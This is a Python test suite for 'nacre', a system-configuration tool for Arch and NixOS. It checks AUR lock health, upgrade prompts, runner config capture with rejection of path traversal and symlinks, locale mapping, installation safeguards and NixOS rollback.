    def test_checkhealth_names_an_unlocked_aur_package(self):
        self.aur_setup({"foo": False}, installed={"foo": "1.0-1"})
        self.assertEqual(
            self.aur_health(),
            "warn  aur       no aur.lock entry for foo; run nacre upgrade aur",
        )

    def test_checkhealth_names_an_aur_package_off_its_locked_version(self):
        self.aur_setup({"foo": False}, installed={"foo": "0.9-1"})
        self.aur_lock({"foo": self.entry("foo", "a" * 40, "1.0-1")})
        self.assertIn("foo 0.9-1 (locked 1.0-1)", self.aur_health())

    def test_checkhealth_accepts_a_held_aur_package_off_its_lock(self):
        self.aur_setup({"foo": True}, installed={"foo": "0.9-1"})
        self.aur_lock({"foo": self.entry("foo", "a" * 40, "1.0-1")})
        self.assertEqual(
            self.aur_health(), "ok    aur       AUR packages match aur.lock"
        )

    def test_upgrade_self_offers_upgrade_system_for_missing_packages(self):
        env, _ = self.upgrade_machine("github:abnertu/nacre", "a" * 40)
        status, output = self.run_nacre_answering(
            ["upgrade", "self"], "y\ny\n", SWITCH_STATUS="3", **env
        )
        self.assertEqual(status, 0, output)
        self.assertIn("Run nacre upgrade system now?", output)
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy", "deploy --update"])

    def run_nacre_answering(self, args, answers, **env):
        """Run nacre on a terminal that has `answers` typed ahead."""
        master, slave = pty.openpty()
        try:
            os.write(master, answers.encode())
            result = subprocess.run(
                [NACRE, *args],
                env=(self.env | env),
                stdin=slave,
                stdout=slave,
                stderr=slave,
                timeout=10,
            )
        finally:
            os.close(slave)
        output = bytearray()
        try:
            while True:
                try:
                    chunk = os.read(master, 65536)
                except OSError as error:
                    if error.errno != errno.EIO:
                        raise
                    break
                if not chunk:
                    break
                output.extend(chunk)
        finally:
            os.close(master)
        return result.returncode, output.decode().replace("\r\n", "\n")

    def run_nacre_interrupting(self, args, answers, marker, count, **env):
        """Run nacre on a terminal with `answers` typed ahead. Once the output
        holds `marker` `count` times, stop reading for a moment, so that nacre
        blocks in a long write, then send SIGINT and read on."""
        master, slave = pty.openpty()
        process = subprocess.Popen(
            [NACRE, *args],
            env=(self.env | env),
            stdin=slave,
            stdout=slave,
            stderr=slave,
        )
        os.close(slave)
        os.write(master, answers.encode())
        output = bytearray()
        deadline = time.monotonic() + 10
        sent = False
        try:
            while True:
                if time.monotonic() > deadline:
                    raise TimeoutError(output.decode(errors="replace"))
                readable, _, _ = select.select([master], [], [], 0.2)
                if readable:
                    try:
                        chunk = os.read(master, 65536)
                    except OSError as error:
                        if error.errno != errno.EIO:
                            raise
                        break
                    if not chunk:
                        break
                    output.extend(chunk)
                if not sent and output.count(marker) >= count:
                    time.sleep(0.5)
                    process.send_signal(signal.SIGINT)
                    sent = True
            status = process.wait(timeout=10)
        finally:
            if process.poll() is None:
                process.kill()
                process.wait()
            os.close(master)
        self.assertTrue(sent, output.decode(errors="replace"))
        return status, output.decode().replace("\r\n", "\n")

    def runner_install(self):
        env = self.prepare_install()
        source = self.root / "public"
        source.mkdir()
        (source / "ca").mkdir()
        (source / "ca/public.crt").write_text("synthetic public certificate\n")
        (source / "lookup").mkdir()
        (source / "base.toml").write_text(
            '[gitlab]\nca_certificate = "ca/public.crt"\n'
        )
        (source / "frontend.toml").write_text('extends = "lookup/../base.toml"\n')
        controls = "".join(chr(value) for value in range(1, 32))
        nested = source / (
            'nested ${1+1} "quoted" \\ [ab]*? Unicode 台 control' + controls
        )
        nested.mkdir()
        (nested / "dotnet.toml").write_text('extends = "../base.toml"\n')
        # Unselected files must never enter the captured source or checkout.
        (source / "unselected.txt").write_text("synthetic excluded payload\n")
        selected = [source / "frontend.toml", nested / "dotnet.toml"]
        env |= {
            "NACRE_TEST_STORE": f"local?store={self.root}/store&state={self.root}/state&log={self.root}/log",
            "NIX_CONFIG": "experimental-features = nix-command flakes\n",
        }
        args = ["install", "--role", "runner"]
        for file in selected:
            args += ["--runner-config", str(file)]
        return source, selected, args, env

    def test_runner_install_captures_public_files_before_building(self):
        source, selected, args, env = self.runner_install()
        for machine in (self.root / "fresh", self.flake):
            with self.subTest(machine=machine):
                result = self.run_nacre(
                    "--dir",
                    str(machine),
                    *args,
                    NACRE_TEST_TRACKED=str(machine),
                    **env,
                )
                self.assertEqual(result.returncode, 0, result.stderr)
                expected = [
                    Path("frontend.toml"),
                    selected[1].relative_to(source),
                    Path("base.toml"),
                    Path("ca/public.crt"),
                ]
                actual = sorted(
                    p.relative_to(machine / "runners")
                    for p in (machine / "runners").rglob("*")
                    if p.is_file()
                )
                self.assertEqual(
                    actual, sorted([*expected, Path("lookup/.nix-config-directory")])
                )
                self.assertTrue((machine / "runners/lookup").is_dir())
                for file in expected:
                    self.assertEqual(
                        (machine / "runners" / file).read_bytes(),
                        (source / file).read_bytes(),
                    )
                evaluated = subprocess.run(
                    [
                        NIX,
                        "--store",
                        env["NACRE_TEST_STORE"],
                        "eval",
                        "--impure",
                        "--json",
                        "--expr",
                        f'let source = builtins.fetchGit {{ url = "{machine}"; }}; in '
                        'builtins.map toString ((import (source + "/configuration.nix") {}).services.gitlabRunner.configFiles)',
                    ],
                    env=self.env | env,
                    text=True,
                    capture_output=True,
                )
                self.assertEqual(evaluated.returncode, 0, evaluated.stderr)
                snapshot_paths = json.loads(evaluated.stdout)
                snapshot = Path(snapshot_paths[0]).parent
                self.assertEqual(
                    [str(Path(p).relative_to(snapshot)) for p in snapshot_paths],
                    [str(file.relative_to(source)) for file in selected],
                )
                # A Git-filtered closure must still pass the real packaged capture helper.
                roundtrip_args = [
                    "--dir",
                    str(self.root / (machine.name + "-roundtrip")),
                    "install",
                    "--role",
                    "runner",
                ]
                for copied in snapshot_paths:
                    roundtrip_args += ["--runner-config", copied]
                roundtrip = self.run_nacre(*roundtrip_args, **env)
                self.assertEqual(roundtrip.returncode, 0, roundtrip.stderr)
                for copied in snapshot_paths:
                    path = Path(copied)
                    base = path.parent / tomllib.loads(path.read_text())["extends"]
                    certificate = (
                        base.parent
                        / tomllib.loads(base.read_text())["gitlab"]["ca_certificate"]
                    )
                    self.assertEqual(
                        certificate.read_text(), "synthetic public certificate\n"
                    )
                self.assertEqual(
                    [c for c in self.recorded() if c.startswith("deploy")],
                    ["deploy --plan", "deploy --plan"],
                )
                self.calls.unlink()

    def test_runner_install_rejects_invalid_sources_before_writing(self):
        source, _, args, env = self.runner_install()
        original = (self.flake / "configuration.nix").read_bytes()
        file = source / "frontend.toml"
        outside = self.root / "outside.toml"
        outside.write_text("# synthetic outside source\n")
        (source / "link.toml").symlink_to(outside)
        for contents in (
            "[invalid TOML",
            'extends = "missing.toml"',
            'extends = "../outside.toml"',
            'extends = "link.toml"',
        ):
            with self.subTest(contents=contents):
                file.write_text(contents)
                result = self.run_nacre(*args, "--yes", **env)
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertEqual(
                    (self.flake / "configuration.nix").read_bytes(), original
                )
                self.assertFalse((self.flake / "runners").exists())
                self.assertFalse(
                    any(
                        c.startswith("deploy") or " build " in c
                        for c in self.recorded()
                    )
                )

    def test_runner_install_stages_only_literal_public_paths(self):
        source, _, args, env = self.runner_install()
        selected = source / "glob*/dotnet.toml"
        selected.parent.mkdir()
        selected.write_text('extends = "../base.toml"\n')
        args[-1] = str(selected)
        unrelated = self.flake / "runners/glob-foreign/dotnet.toml"
        unrelated.parent.mkdir(parents=True)
        unrelated.write_text("# unrelated synthetic policy\n")
        result = self.run_nacre(*args, **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        tracked = subprocess.run(
            [
                "git",
                "-C",
                str(self.flake),
                "ls-files",
                "--error-unmatch",
                "--",
                "runners/glob-foreign/dotnet.toml",
            ],
            capture_output=True,
        )
        self.assertNotEqual(tracked.returncode, 0)
        self.assertEqual(unrelated.read_text(), "# unrelated synthetic policy\n")

    def test_runner_install_preserves_identical_files_and_rejects_conflicts(self):
        source, _, args, env = self.runner_install()
        destination = self.flake / "runners"
        destination.mkdir()
        target = destination / "frontend.toml"
        target.write_bytes((source / "frontend.toml").read_bytes())
        os.utime(target, ns=(123456789, 123456789))
        before = target.stat()
        result = self.run_nacre(*args, **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            (target.stat().st_ino, target.stat().st_mtime_ns),
            (before.st_ino, before.st_mtime_ns),
        )
        original = (self.flake / "configuration.nix").read_bytes()
        for target in (
            destination / "frontend.toml",
            destination / "lookup/.nix-config-directory",
        ):
            saved = target.read_bytes()
            for conflict in ("different content", "symlink"):
                with self.subTest(target=target.name, conflict=conflict):
                    target.unlink()
                    if conflict == "symlink":
                        target.symlink_to(source / "frontend.toml")
                    else:
                        target.write_text(conflict)
                    self.calls.unlink(missing_ok=True)
                    result = self.run_nacre(*args, "--force", "--yes", **env)
                    self.assertEqual(result.returncode, 2, result.stderr)
                    self.assertIn("Runner destination", result.stderr)
                    self.assertEqual(
                        (self.flake / "configuration.nix").read_bytes(), original
                    )
                    self.assertFalse(
                        any(
                            c.startswith("deploy") or " build " in c
                            for c in self.recorded()
                        )
                    )
            target.unlink()
            target.write_bytes(saved)

    def test_install_refuses_before_writing(self):
        cases = (
            ({}, ("--user", "bob")),
            ({}, ("--hostname", "Bad.Name")),
            # useradd and hostnamectl accept at most 32 characters.
            ({}, ("--hostname", "h" * 33)),
            ({}, ("--snapshot", "2026-13-01")),
            ({"wheel": "someone"}, ()),
            ({}, ("--role", "runner")),
            ({}, ("--runner-config", "/synthetic/frontend.toml")),
        )
        for setup, args in cases:
            with self.subTest(args=args, setup=setup):
                self.tearDown_install()
                env = self.prepare_install(**setup)
                result = self.run_nacre("install", "--yes", *args, **env)
                self.assertEqual(result.returncode, 2)
                self.assertEqual(
                    (self.flake / "configuration.nix").read_text(),
                    "# shipped example\n",
                )
                self.assertEqual(self.recorded(), [])

    FALLBACK = "is not a supported UTF-8 locale"

    def install_locale(self, *args, **env):
        """Install into a fresh fixture; the result and the written `lang`."""
        self.tearDown_install()
        result = self.run_nacre(
            "install", "--yes", *args, **(self.prepare_install() | env)
        )
        written = (self.flake / "configuration.nix").read_text()
        lang = re.search(r'lang = "([^"]*)";', written)
        return result, lang[1] if lang else None

    def test_install_maps_lang_to_a_supported_locale(self):
        for lang, expected in (
            ("ur_PK.UTF-8", "ur_PK"),
            ("sr_RS.utf8@latin", "sr_RS@latin"),
            ("en_US.utf8", "en_US.UTF-8"),
            # glibc compares the codeset without case and dashes.
            ("en_US.UTF8", "en_US.UTF-8"),
            ("en_US.utf-8", "en_US.UTF-8"),
        ):
            with self.subTest(lang=lang):
                result, written = self.install_locale(LANG=lang)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(written, expected)
                self.assertNotIn(self.FALLBACK, result.stdout + result.stderr)

    def test_install_falls_back_from_an_unsupported_lang_with_one_line(self):
        for lang in ("C", "en_US", "es_419.UTF-8"):
            with self.subTest(lang=lang):
                result, written = self.install_locale(LANG=lang)
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(written, "en_US.UTF-8")
                line = (
                    f"LANG={lang} is not a supported UTF-8 locale; "
                    "the locale is en_US.UTF-8"
                )
                self.assertEqual(result.stderr.splitlines().count(line), 1)
                self.assertNotIn(self.FALLBACK, result.stdout)
        result, written = self.install_locale("--locale", "sr_RS@latin", LANG="C")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(written, "sr_RS@latin")
        self.assertNotIn(self.FALLBACK, result.stdout + result.stderr)

    def test_install_refuses_an_unsupported_locale_option(self):
        for locale in ("en_US", "zz_ZZ.UTF-8", "ur_PK.UTF-8", "es_419.UTF-8"):
            with self.subTest(locale=locale):
                result, _ = self.install_locale("--locale", locale)
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn(
                    "select a supported UTF-8 locale such as en_US.UTF-8",
                    result.stderr,
                )
                self.assertEqual(
                    (self.flake / "configuration.nix").read_text(),
                    "# shipped example\n",
                )

    def test_install_refuses_a_supported_list_without_utf8_entries(self):
        for text in ("", "en_US ISO-8859-1\n"):
            with self.subTest(text=text):
                self.tearDown_install()
                env = self.prepare_install()
                (self.root / "machine/usr/share/i18n/SUPPORTED").write_text(text)
                result = self.run_nacre("install", "--yes", **env, LANG="en_US.utf8")
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertIn(
                    "/usr/share/i18n/SUPPORTED has no UTF-8 locale", result.stderr
                )
                self.assertEqual(
                    (self.flake / "configuration.nix").read_text(),
                    "# shipped example\n",
                )

    def test_install_without_a_supported_list_keeps_lang(self):
        env = self.prepare_install()
        (self.root / "machine/usr/share/i18n/SUPPORTED").unlink()
        result = self.run_nacre("install", "--yes", **env, LANG="en_US.utf8")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(
            'lang = "en_US.UTF-8";', (self.flake / "configuration.nix").read_text()
        )
        self.assertNotIn(self.FALLBACK, result.stdout + result.stderr)

    def machine_repository(self):
        """A bare machine repository whose flake pins Nacre v0.9.0."""
        work = self.root / "machine-work"
        work.mkdir()
        (work / "flake.nix").write_text(
            '{ inputs.nacre.url = "github:abnertu/nacre/v0.9.0"; outputs = _: { }; }\n'
        )
        (work / "flake.lock").write_text(self.lock("a" * 40, "v0.9.0"))
        (work / "configuration.nix").write_text("# restored machine\n")
        identity = ["-c", "user.name=t", "-c", "user.email=t@t"]
        for args in (["init", "-q"], ["add", "."], ["commit", "-qm", "machine"]):
            subprocess.run(["git", "-C", str(work), *identity, *args], check=True)
        bare = self.root / "machine.git"
        subprocess.run(
            ["git", "clone", "-q", "--bare", str(work), str(bare)], check=True
        )
        return str(bare)

    def test_install_from_a_repository_clones_upgrades_and_updates(self):
        env = self.prepare_install()
        remote, _ = self.release_remote("v0.9.0", "v0.10.0")
        env["NACRE_TEST_RELEASE_REMOTE"] = remote
        machine = self.root / "restored"
        result = self.run_nacre(
            "--dir",
            str(machine),
            "install",
            "--repo",
            self.machine_repository(),
            "--yes",
            **env,
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertTrue((machine / ".git").is_dir())
        self.assertIn("/v0.10.0", (machine / "flake.nix").read_text())
        self.assertEqual(
            (machine / "configuration.nix").read_text(), "# restored machine\n"
        )
        self.assertEqual(len(self.updates()), 1)
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy --update"])

    def test_install_from_a_repository_refuses_before_writing(self):
        env = self.prepare_install()
        remote, _ = self.release_remote("v0.9.0", "v0.10.0")
        env["NACRE_TEST_RELEASE_REMOTE"] = remote
        repository = self.machine_repository()
        occupied = self.root / "occupied"
        occupied.mkdir()
        (occupied / "notes").write_text("keep\n")
        flakeless = self.root / "flakeless-work"
        flakeless.mkdir()
        (flakeless / "README").write_text("no flake\n")
        identity = ["-c", "user.name=t", "-c", "user.email=t@t"]
        for git_args in (["init", "-q"], ["add", "."], ["commit", "-qm", "x"]):
            subprocess.run(
                ["git", "-C", str(flakeless), *identity, *git_args], check=True
            )
        before = sorted(p.name for p in self.root.iterdir())
        for machine, args, extra in (
            (occupied, ("--repo", repository), {}),
            (self.root / "fresh", ("--repo", str(flakeless)), {}),
            (self.root / "fresh", ("--repo", str(self.root / "absent.git")), {}),
            (self.root / "fresh", ("--repo", repository, "--role", "minimal"), {}),
            (
                self.root / "fresh",
                ("--repo", repository),
                {"NACRE_TEST_RELEASE_REMOTE": str(self.root / "absent")},
            ),
            (
                self.root / "fresh",
                (),
                {
                    "NACRE_TEST_RELEASE_REMOTE": str(self.root / "absent"),
                    "NACRE_TEST_REVISION": "b" * 40,
                },
            ),
        ):
            with self.subTest(machine=machine.name, args=args, extra=sorted(extra)):
                result = self.run_nacre(
                    "--dir", str(machine), "install", *args, "--yes", **(env | extra)
                )
                self.assertEqual(result.returncode, 2, result.stderr)
                self.assertEqual(self.deploys(), [])
                if machine == occupied:
                    self.assertEqual(
                        sorted(p.name for p in occupied.iterdir()), ["notes"]
                    )
                else:
                    self.assertFalse(machine.exists())
                self.assertEqual(sorted(p.name for p in self.root.iterdir()), before)

    def test_install_keeps_uncommitted_configuration(self):
        env = self.prepare_install()
        (self.flake / "configuration.nix").write_text("# local edits\n")
        result = self.run_nacre("install", "--yes", **env)
        self.assertEqual(result.returncode, 2)
        self.assertIn("uncommitted", result.stderr)
        self.assertEqual(
            (self.flake / "configuration.nix").read_text(), "# local edits\n"
        )
        self.assertEqual(
            self.run_nacre("install", "--yes", "--force", **env).returncode, 0
        )

    def test_install_refuses_an_untracked_configuration(self):
        env = self.prepare_install()
        git = [
            "git",
            "-C",
            str(self.flake),
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
        ]
        subprocess.run([*git, "rm", "-q", "--cached", "configuration.nix"], check=True)
        subprocess.run([*git, "commit", "-qm", "untrack"], check=True)
        result = self.run_nacre("install", "--yes", **env)
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("uncommitted", result.stderr)
        self.assertEqual(
            (self.flake / "configuration.nix").read_text(), "# shipped example\n"
        )

    def new_machine(self):
        """A machine flake that a first `nacre install --yes` created; no commit."""
        env = self.prepare_install()
        remote, _ = self.release_remote(self.released_tag())
        env["NACRE_TEST_RELEASE_REMOTE"] = remote
        machine = self.root / "created"
        result = self.run_nacre("--dir", str(machine), "install", "--yes", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.calls.unlink()
        return machine, env

    def test_install_runs_again_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        result = self.run_nacre(
            "--dir", str(machine), "install", "--snapshot", "2026-01-03", "--yes", **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(
            'arch.snapshot = "2026-01-03";', (machine / "configuration.nix").read_text()
        )
        self.assertEqual(self.deploys(), ["deploy --plan", "deploy --update"])

    def test_install_keeps_an_edit_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        (machine / "configuration.nix").write_text("# local edits\n")
        result = self.run_nacre("--dir", str(machine), "install", "--yes", **env)
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("uncommitted", result.stderr)
        self.assertEqual((machine / "configuration.nix").read_text(), "# local edits\n")
        self.assertEqual(self.deploys(), [])
        result = self.run_nacre(
            "--dir", str(machine), "install", "--yes", "--force", **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_install_refuses_a_configuration_that_git_ignores(self):
        machine, env = self.new_machine()
        git = ["git", "-C", str(machine)]
        subprocess.run([*git, "rm", "-q", "--cached", "configuration.nix"], check=True)
        (machine / ".gitignore").write_text("configuration.nix\n")
        result = self.run_nacre(
            "--dir", str(machine), "install", "--yes", "--force", **env
        )
        self.assertEqual(result.returncode, 2, result.stderr)
        self.assertIn("configuration.nix", result.stderr.splitlines()[-1])
        self.assertNotIn("Traceback", result.stderr)
        self.assertEqual(self.deploys(), [])

    def test_install_runs_after_an_upgrade_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        args = ["--dir", str(machine), "install", "--yes"]
        result = self.run_nacre(*args, "--snapshot", "2020-01-01", **env)
        self.assertEqual(result.returncode, 0, result.stderr)
        result = self.run_nacre(
            "--dir", str(machine), "upgrade", "system", NACRE_ROOT=str(self.root)
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotIn('"2020-01-01"', (machine / "configuration.nix").read_text())
        result = self.run_nacre(*args, **env)
        self.assertEqual(result.returncode, 0, result.stderr)

    def test_install_runs_a_third_time_in_a_checkout_without_a_commit(self):
        machine, env = self.new_machine()
        for snapshot in ("2026-01-03", "2026-01-04"):
            result = self.run_nacre(
                "--dir", str(machine), "install", "--snapshot", snapshot, "--yes", **env
            )
            self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(
            'arch.snapshot = "2026-01-04";', (machine / "configuration.nix").read_text()
        )

    def tearDown_install(self):
        shutil.rmtree(self.flake / ".git", ignore_errors=True)
        shutil.rmtree(self.root / "machine", ignore_errors=True)
        self.calls.unlink(missing_ok=True)

    def test_usage_errors_run_nothing(self):
        for args in (
            (),
            ("bogus",),
            ("switch", "extra"),
            ("ai", "prepare", "everything"),
            ("rollback", "latest"),
        ):
            with self.subTest(args):
                self.assertEqual(self.run_nacre(*args).returncode, 2)
        self.assertEqual(self.recorded(), [])

    def nixos_machine(self):
        """A NixOS checkout: a committed Git flake, a current and a booted system."""
        git = [
            "git",
            "-C",
            str(self.flake),
            "-c",
            "user.name=t",
            "-c",
            "user.email=t@t",
        ]
        subprocess.run([*git[:3], "init", "-q"], check=True)
        subprocess.run([*git, "add", "flake.nix"], check=True)
        subprocess.run([*git, "commit", "-qm", "init"], check=True)
        head = subprocess.run(
            [*git[:3], "rev-parse", "HEAD"], capture_output=True, text=True, check=True
        ).stdout.strip()
        (self.root / "etc").mkdir(exist_ok=True)
        (self.root / "etc/NIXOS").write_text("")
        for system in ("current-system", "booted-system"):
            (self.root / "run" / system).mkdir(parents=True)
            (self.root / "run" / system / "kernel").symlink_to(self.root / "kernel-a")
        bin_dir = self.root / "bin"
        self.script(bin_dir / "nixos-version", 'echo "${SYSTEM_REVISION:-}"')
        self.script(
            bin_dir / "systemctl",
            'case "$*" in\n'
            '  "--failed --output=json") echo "${FAILED:-[]}" ;;\n'
            '  "--user --failed --output=json") echo "[]" ;;\n'
            "  *) exit 1 ;;\n"
            "esac",
        )
        return head, {"NACRE_ROOT": str(self.root)}

    def test_nixos_rollback_sets_the_system_profile_and_switches(self):
        _, env = self.nixos_machine()
        profile = self.system_generations("system")
        self.assertEqual(self.run_nacre("rollback", **env).returncode, 0)
        target = self.root / "system-5"
        calls = self.recorded()
        self.assertEqual(calls[0], f"sudo nix-env -p {profile} --set {target}")
        self.assertTrue(
            calls[1].startswith("sudo systemd-run")
            and calls[1].endswith(f"{target}/bin/switch-to-configuration switch")
        )

    def test_nixos_refuses_arch_only_commands(self):
        _, env = self.nixos_machine()
        for args in (
            ("uninstall",),
            ("forget", "file:x"),
            ("changes",),
            ("ai", "prepare"),
            ("hotspot", "prepare"),
        ):
            with self.subTest(args):
                result = self.run_nacre(*args, **env)
                self.assertEqual(result.returncode, 2)
                self.assertIn(f"{args[0]} is not supported on NixOS", result.stderr)
        self.assertFalse(
            any(call.startswith(("deploy", "sudo")) for call in self.recorded())
        )

    def test_nixos_noctalia_runs_the_app(self):
        _, env = self.nixos_machine()
        for action in ("deploy", "capture"):
            with self.subTest(action):
                result = self.run_nacre("noctalia", action, NIX_STATUS="3", **env)
                self.assertEqual(result.returncode, 3, result.stderr)
                self.assertIn(f"#noctalia-config -- {action} ", self.recorded()[-1])
        self.run_nacre("--verbose", "noctalia", "deploy", **env)
        self.assertTrue(self.recorded()[-1].endswith(" --verbose"))

    def test_install_refuses_on_nixos(self):
        (self.root / "etc").mkdir()
        (self.root / "etc/NIXOS").write_text("")
        result = self.run_nacre("install", "--yes", NACRE_ROOT=str(self.root))
        self.assertEqual(result.returncode, 2)
        self.assertIn("install is not supported on NixOS", result.stderr)
        self.assertEqual(self.recorded(), [])

    def test_nixos_packages_reads_the_current_system(self):
        _, env = self.nixos_machine()
        user = pwd.getpwuid(os.getuid()).pw_name
        rows = [
            {
                "name": "curl",
                "native": "curl",
                "manager": "nixos",
                "owner": "base",
                "kind": "required",
                "hold": False,
                "homes": [],
            },
            {
                "name": "qemu-desktop",
                "native": "qemu",
                "manager": "nixos",
                "owner": "kvm",
                "kind": "required",
                "hold": False,
                "homes": [],
            },
            {
                "name": "nix-output-monitor",
                "native": None,
                "manager": "home-manager",
                "owner": "profile-dev",
                "kind": "default",
                "hold": False,
                "homes": [user],
            },
        ]
        (self.root / "manifest.json").write_text(json.dumps(rows))
        (self.root / "run/current-system/nacre-packages.json").write_text('["curl"]')
        result = self.run_nacre(
            "packages", FAKE_EVAL=str(self.root / "manifest.json"), **env
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        table = {
            line.split()[0]: line.split()
            for line in result.stdout.split("\n\n")[0].splitlines()[1:]
        }
        self.assertEqual(table["curl"][2:], ["NixOS", "base", "required", "installed"])
        self.assertEqual(table["qemu-desktop"][-1], "pending")
        self.assertEqual(table["nix-output-monitor"][-1], "pending")
        self.assertNotIn("Unmanaged", result.stdout)
        self.assertNotIn("Duplicates", result.stdout)

    def test_nixos_checkhealth_reports_nixos_findings(self):
        head, env = self.nixos_machine()
        self.script(
            self.root / "bin/noctalia-config",
            'echo "Noctalia preferences match the declaration"',
        )
        (self.flake / "untracked.txt").write_text("")
        result = self.run_nacre("checkhealth", SYSTEM_REVISION=head, **env)
        self.assertEqual(result.returncode, 0, result.stdout)
        labels = [line.split()[1] for line in result.stdout.splitlines()]
        self.assertEqual(
            labels,
            [
                "switch",
                "kernel",
                "failed",
                "started",
                "noctalia",
                "leftover",
                "develop",
            ],
        )

        (self.root / "run/booted-system/kernel").unlink()
        (self.root / "run/booted-system/kernel").symlink_to(self.root / "kernel-b")
        (self.flake / "flake.nix").write_text("{ }")
        self.script(
            self.root / "bin/noctalia-config",
            'echo "Uncaptured Noctalia changes in: bar; run nacre noctalia capture"\n'
            "exit 3",
        )
        result = self.run_nacre(
            "checkhealth",
            SYSTEM_REVISION="0" * 40,
            FAILED='[{"unit": "broken.service", "active": "failed"}]',
            **env,
        )
        self.assertEqual(result.returncode, 1)
        warnings = {
            line.split()[1]: line
            for line in result.stdout.splitlines()
            if line.startswith("warn")
        }
        self.assertEqual(sorted(warnings), ["failed", "kernel", "noctalia", "switch"])
        self.assertIn("Uncaptured Noctalia changes in: bar", warnings["noctalia"])
        self.assertIn("0" * 40, warnings["switch"])
        self.assertIn("uncommitted", warnings["switch"])
        self.assertIn("reboot", warnings["kernel"])

        unrecorded = self.run_nacre("checkhealth", **env)
        self.assertIn("pass self to nacre.lib.mkFlake", unrecorded.stdout)


if __name__ == "__main__":
    unittest.main()
